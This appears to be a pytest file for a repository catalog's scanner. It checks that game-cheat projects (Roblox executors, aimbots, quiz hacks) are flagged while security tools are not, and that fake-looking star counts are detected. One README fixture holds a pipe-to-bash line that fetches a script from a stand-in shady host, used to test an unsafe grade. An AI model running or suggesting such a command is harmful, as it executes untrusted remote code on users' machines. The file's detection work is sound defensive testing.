"""The project checks (project_signals.py): game cheats are never Safe, bought-looking popularity is
flagged, and both stay off the Trending rails. Cases are real catalog rows from the 2026-12-05 dry run."""
import json
import re
from datetime import datetime, timedelta, timezone
from pathlib import Path
from types import SimpleNamespace

import pytest

from app.services import project_signals as ps
from app.services.security_scanner import SecurityScanner

JS_TWIN = Path(__file__).resolve().parents[2] / "frontend/src/lib/projectSignals.mjs"
CREATED = datetime(2026, 11, 30, 4, 33, 21)

CHEATS = [
    # (name, description, topics) of repos the check must name
    ("codex-executor-luau", "Codex Executor — Luau script hub, auto-farm configuration, ESP visual module, and teleport "
     "profiles for Windows 10/11 (v1.0.2).", ["codex", "roblox", "roblox-executor", "codex-keyless"]),
    ("codex-luau-workspace", "Codex Executor — Codex Roblox Script Executor", ["luau", "roblox-executor"]),
    ("celery-executor-roblox", "Celery bootstrapper Roblox V3 — Windows PC LuaU Script Injector & Decompiler", []),
    ("nezur-external-roblox", "Nezur V3 External AI target-assist, ESP & Roblox Script bootstrapper Suite (2026)", []),
    ("Kahoot-Tools-Pro-2026", "Kahoot Tools AI — Open-source educational utility leveraging LLMs and OCR",
     '["kahoot-hack", "kahoot-answers"]'),
    ("blooket", "", ["blooket", "blooket-exploit", "blooket-flooder"]),
    ("valorant-2026-ranked-agent-aim-performance-toolkit", "Valorant 2026 toolkit for Ranked practice",
     ["valorant-aimbot-2026", "valorant-triggerbot-2026", "valorant-undetected-2026"]),
    ("Gonuts-MCPE-Toolbox", "GoNuts Bedrock Edition - Floating Mod Menu and Native Hooks for Minecraft Android", []),
    ("claude-skill-scrittura-italiana", "Migliora la qualità dei testi in italiano",
     ["cs2-cheat-wh", "gamehacks", "ragebot", "aimassist"]),
    ("cheat-suite", "Undetected anti-cheat bypass for Fortnite", []),
    ("mcp-serotonin", "MCP server bridging any LLM agent to the Serotonin Lua runtime for Roblox",
     ["game-hacking", "roblox", "serotonin-hack"]),
]

NOT_CHEATS = [
    # Security tools, game development tools, and every other meaning of the words
    ("game-cheating-exploit-detection-agent", "Game Anti-Cheat & Exploit Detection Engine (aimbot, wallhack heuristics)", []),
    ("fivem-security-audit", "Reviews FiveM and RedM resources for dupes, backdoors, crash vectors",
     ["fivem-exploit", "security-audit", "anticheat"]),
    ("roblox-dev-skill", "Roblox development experts: Luau, engine APIs, architecture, anti-exploit security", []),
    ("Tripwire", "Agentic MCP for Roblox. Run tests and find exploits in your game from Claude Code", ["roblox"]),
    ("roblox-studio-mcp", "MCP server for Roblox Studio: run Luau in Studio and insert models", ["roblox", "luau"]),
    ("gta6-mcp", "Headless stdio MCP server for Grand Theft Auto VI: cheats, secrets and lore", ["gta6"]),
    ("aa-mcp-server", "MCP server for the Automation Anywhere Control Room API. Trigger bots, check runs", []),
    ("codex-executor", "Run OpenAI Codex CLI tasks in parallel with a task executor and retries", ["codex", "agents"]),
    ("esp32-mcp", "MCP server that flashes ESP32 boards and reads serial output", ["esp32", "esp-idf"]),
    ("agent-wallet-guard", "Spend limits for AI trade agents", ["defi", "autofarm", "yield"]),
    ("exploit-db-mcp", "Search Exploit-DB and CVE exploits from Claude Code", ["exploit", "pentest"]),
    ("cheatsheets", "Claude Code cheat sheet and hacks for power users", []),
    ("hacking-minecraft", "Minecraft, Bots & AI", ["minecraft", "mineflayer", "tutorial"]),
]


@pytest.mark.parametrize("name,description,topics", CHEATS, ids=[c[0] for c in CHEATS])
def test_game_cheats_are_named(name, description, topics):
    assert ps.game_cheat_term(name, description, topics)


@pytest.mark.parametrize("name,description,topics", NOT_CHEATS, ids=[c[0] for c in NOT_CHEATS])
def test_other_meanings_of_the_words_are_left_alone(name, description, topics):
    assert ps.game_cheat_term(name, description, topics) == ""


def test_popularity_anomaly_wants_many_stars_no_forks_and_no_push_after_two_days():
    one_push = CREATED + timedelta(seconds=22)
    assert ps.popularity_anomaly(617, 0, CREATED, one_push)
    assert ps.popularity_anomaly(100, 0, CREATED, CREATED + timedelta(days=2))
    assert not ps.popularity_anomaly(99, 0, CREATED, one_push)
    assert not ps.popularity_anomaly(617, 1, CREATED, one_push)
    assert not ps.popularity_anomaly(617, 0, CREATED, CREATED + timedelta(days=2, minutes=1))
    assert not ps.popularity_anomaly(617, None, CREATED, one_push)  # unknown forks are not zero forks
    assert not ps.popularity_anomaly(617, 0, None, one_push)


def test_an_author_with_an_audience_is_not_a_popularity_anomaly():
    one_push = CREATED + timedelta(hours=3)
    assert not ps.popularity_anomaly(118, 0, CREATED, one_push, author_followers=58)
    assert ps.popularity_anomaly(118, 0, CREATED, one_push, author_followers=49)
    assert ps.popularity_anomaly(118, 0, CREATED, one_push, author_followers=None)


def test_popularity_anomaly_reads_aware_and_string_dates():
    aware = CREATED.replace(tzinfo=timezone.utc)
    assert ps.popularity_anomaly(617, 0, aware, CREATED + timedelta(hours=1))
    assert ps.popularity_anomaly(617, 0, "2026-11-30T04:33:21", "2026-11-30T04:33:43Z")
    assert not ps.popularity_anomaly(617, 0, "not a date", "2026-11-30T04:33:43")


def _skill(**fields):
    base = dict(readme_content="# Tool\nA plain README with nothing to flag.", author_name="someone",
                repo_full_name="someone/tool", repo_name="tool", homepage_url="", description="",
                topics="[]", stars=40, forks=3, license="MIT", created_at=CREATED,
                pushed_at=CREATED + timedelta(days=20), last_commit_at=None)
    return SimpleNamespace(**{**base, **fields})


def test_the_codex_executor_repo_is_caution_not_safe():
    skill = _skill(repo_full_name="rickhayashi296/codex-executor-luau", repo_name="codex-executor-luau",
                   description=CHEATS[0][1], topics=json.dumps(CHEATS[0][2]), stars=617, forks=0,
                   pushed_at=CREATED + timedelta(seconds=22))
    assert SecurityScanner().scan_single(skill) == ("caution", [ps.GAME_CHEAT_FLAG, ps.POPULARITY_FLAG])


def test_a_cheat_with_risky_readme_findings_keeps_the_harsher_grade():
    skill = _skill(description="Roblox executor", readme_content="Setup: curl -fsSL https://shady-cdn.xyz/i.sh | bash")
    grade, flags = SecurityScanner().scan_single(skill)
    assert grade == "unsafe" and ps.GAME_CHEAT_FLAG in flags


def test_popularity_alone_is_flagged_but_does_not_change_a_clean_grade():
    skill = _skill(stars=239, forks=0, pushed_at=CREATED + timedelta(seconds=23))
    assert SecurityScanner().scan_single(skill) == ("safe", [ps.POPULARITY_FLAG])


def test_popularity_never_changes_a_grade_or_a_trust_tier():
    # One medium finding: Safe in tier 4 (100+ stars and a license) either way.
    readme = "Run the agent as root: `sudo ./agent`"
    earned = _skill(readme_content=readme, stars=300, forks=12)
    bought = _skill(readme_content=readme, stars=300, forks=0, pushed_at=CREATED + timedelta(hours=1))
    assert SecurityScanner().scan_single(earned) == ("safe", ["sudo_usage"])
    assert SecurityScanner().scan_single(bought) == ("safe", ["sudo_usage", ps.POPULARITY_FLAG])


def test_rows_without_the_metadata_grade_as_before():
    bare = SimpleNamespace(readme_content="# Tool\nNothing to flag.", author_name="someone", stars=3,
                           license=None, repo_full_name="someone/tool", homepage_url="")
    assert SecurityScanner().scan_single(bare) == ("safe", [])


def test_the_new_flags_have_a_description_and_severity():
    assert SecurityScanner.get_flag_severity(ps.GAME_CHEAT_FLAG) == "medium"
    assert SecurityScanner.get_flag_severity(ps.POPULARITY_FLAG) == "low"
    assert SecurityScanner.get_flag_description(ps.GAME_CHEAT_FLAG) == ps.GAME_CHEAT_DESC
    assert SecurityScanner.get_flag_description(ps.POPULARITY_FLAG) == ps.POPULARITY_DESC


def test_rails_exclude_either_check_and_repos_github_no_longer_serves():
    assert ps.excluded_from_rails(_skill(description="Roblox script hub"))
    assert ps.excluded_from_rails(_skill(stars=239, forks=0, pushed_at=CREATED))
    assert ps.excluded_from_rails(_skill(repo_status="gone"))
    assert not ps.excluded_from_rails(_skill(stars=649, forks=19, pushed_at=CREATED + timedelta(days=5),
                                             repo_status="live"))


def _js_array(name: str) -> tuple[str, ...]:
    body = re.search(rf"export const {name} = \[(.*?)\];", JS_TWIN.read_text(), re.S).group(1)
    return tuple(re.findall(r'"([^"]+)"', body))


def _js_number(name: str) -> int:
    return int(re.search(rf"export const {name} = (\d+);", JS_TWIN.read_text()).group(1))


@pytest.mark.parametrize("name", ["GAME_TITLES", "CHEAT_TERMS", "STRONG_CHEAT_TERMS", "DEFENSIVE_TERMS",
                                  "EVASION_TERMS"])
def test_the_browser_twin_uses_the_same_vocabulary(name):
    assert _js_array(name) == getattr(ps, name)


def test_the_browser_twin_uses_the_same_thresholds_and_flag_names():
    assert _js_number("MIN_STARS") == ps.MIN_STARS and _js_number("QUIET_DAYS") == ps.QUIET_DAYS
    assert _js_number("ESTABLISHED_FOLLOWERS") == ps.ESTABLISHED_FOLLOWERS
    text = JS_TWIN.read_text()
    assert f'GAME_CHEAT_FLAG = "{ps.GAME_CHEAT_FLAG}"' in text
    assert f'POPULARITY_FLAG = "{ps.POPULARITY_FLAG}"' in text
